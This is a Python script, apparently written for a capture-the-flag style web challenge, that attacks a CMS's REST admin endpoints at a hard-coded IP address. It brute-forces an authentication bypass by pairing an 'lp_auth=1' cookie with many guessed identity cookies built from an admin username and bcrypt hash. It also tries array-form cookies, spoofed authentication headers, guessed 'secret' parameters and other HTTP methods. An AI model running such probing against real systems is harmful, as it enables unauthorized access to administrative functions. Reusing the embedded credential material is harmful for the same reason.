# -*- coding: utf-8 -*-
"""lp_auth=1 is the HTML gate. REST probably also needs an identity cookie. Test combos."""
import requests, hashlib, base64, itertools, json

B = "http://110.42.47.164:32092"
OPT = B + "/lp-json/lp/v2/admin/options"
STA = B + "/lp-json/lp/v2/admin/stats"

def get(url, cookies=None, headers=None, params=None):
    for _ in range(3):
        try:
            return requests.get(url, cookies=cookies, headers=headers, params=params,
                                timeout=20, allow_redirects=False)
        except Exception:
            pass
    return None

USER = "adm_7f59bf"
HASH = "$2y$10$7fPgbkMZgT04ncGAPfYxUuH1Arg1o4Vk.QQJTXiFpnI5Izc8kunMG"
BODY = HASH[7:]
md5h = hashlib.md5(HASH.encode()).hexdigest()
sha1h = hashlib.sha1(HASH.encode()).hexdigest()
sha256h = hashlib.sha256(HASH.encode()).hexdigest()
md5u = hashlib.md5(USER.encode()).hexdigest()

IDENT_NAMES = ["lp_user", "lp_username", "lp_admin", "lp_uid", "lp_account", "lp_login",
               "lp_name", "user", "username", "user_login", "login", "admin", "account",
               "lp_user_login", "lp_admin_user", "lp_who", "lp_identity", "lp_id"]
IDENT_VALS = [USER, "1", "admin", md5u, base64.b64encode(USER.encode()).decode(),
              USER + ":" + HASH, USER + "|" + HASH, HASH, md5h, sha1h, sha256h, BODY]

print("=== A: lp_auth=1 + identity cookie, %d names x %d vals x 2 routes"
      % (len(IDENT_NAMES), len(IDENT_VALS)))
hits = 0
for url in (OPT, STA):
    for n in IDENT_NAMES:
        for v in IDENT_VALS:
            ck = {"lp_auth": "1", n: v}
            r = get(url, cookies=ck)
            if r is None or r.status_code == 403:
                continue
            hits += 1
            print("  *** %s  %s=%r -> %s %r" % (url.split("/v2/")[1], n, v[:24],
                                                r.status_code, r.text[:400]))
print("  hits=%d" % hits)

print("\n=== B: lp_auth array form / other types")
for ck in [{"lp_auth[]": "1"}, {"lp_auth[0]": "1"}]:
    r = get(OPT, cookies=ck)
    print("  cookie %-16s -> %s %r" % (list(ck)[0], r.status_code, r.text[:150]))

print("\n=== C: header-based identity")
HDRS = {
    "X-LP-Auth": "1", "X-LP-User": USER, "X-LP-Admin": "1",
    "X-LP-Authorization": "1", "X-Auth": "1", "X-Authenticated": "1",
    "X-LP-Credential": USER, "X-LP-Token": "1",
}
for h, v in HDRS.items():
    r = get(OPT, headers={h: v})
    print("  header %-22s=%-12s -> %s" % (h, v, r.status_code))

print("\n=== D: lp_auth=1 combined with secret param (doc says stats takes secret)")
for sec in ["1", "true", USER, "litepress", "secret", ""]:
    r = get(STA, cookies={"lp_auth": "1"}, params={"secret": sec})
    print("  lp_auth=1 & secret=%-12r -> %s %r" % (sec, r.status_code, r.text[:120]))

print("\n=== E: POST with lp_auth=1 (maybe admin opts is POST-only content)")
for m in ["POST", "PUT", "PATCH"]:
    for url in (OPT, STA):
        r = requests.request(m, url, cookies={"lp_auth": "1"}, timeout=20)
        print("  %-6s %-34s -> %s %r" % (m, url.split("/v2/")[1], r.status_code, r.text[:120]))
